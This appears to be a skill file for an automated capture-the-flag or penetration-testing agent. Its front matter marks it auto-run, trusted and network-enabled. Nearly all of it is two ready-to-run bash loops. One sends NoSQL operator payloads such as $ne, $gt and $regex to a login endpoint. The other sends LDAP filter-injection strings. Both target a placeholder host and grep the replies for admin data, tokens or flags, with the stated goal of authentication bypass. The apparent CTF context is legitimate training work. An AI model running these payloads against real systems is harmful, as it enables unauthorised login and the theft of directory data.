---
id: gap-web-nosql-ldap
name: NoSQL and LDAP injection
description: Probe JSON/login parameters for NoSQL operator injection and LDAP filter injection.
category: web
triggers: [nosql, ldap, mongo, injection, auth bypass]
tools: [curl, grep]
artifacts: []
requires: [target]
auto: true
trusted: true
priority: 83
network: true
validation: authored
version: 1.0.0
level: advanced
depends_on: [web-category-overview, challenge-login-bypass-37376e]
references: [skill:web-category-overview, skill:challenge-login-bypass-37376e]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: authored
---
# NoSQL / LDAP injection

## Steps

### 1. NoSQL operator payloads

```bash
for p in '{"$ne":null}' '{"$gt":""}' '{"$regex":".*"}' '{"username":{"$ne":null},"password":{"$ne":null}}'; do
  echo "== $p"
  curl -sS --max-time 10 -X POST -H 'Content-Type: application/json' \
    --data "$p" "{target}" 2>/dev/null | head -c 2000
  echo
done
```

### 2. LDAP filter payloads

```bash
for p in '*)(uid=*' '*)(|(uid=*))' 'admin)(&(password=*))'; do
  curl -sS --max-time 10 -G --data-urlencode "user=$p" "{target}" 2>/dev/null \
    | grep -aE 'admin|token|flag\{' | head -5
done
```

## Expected

Authentication bypass, directory data, or the flag.
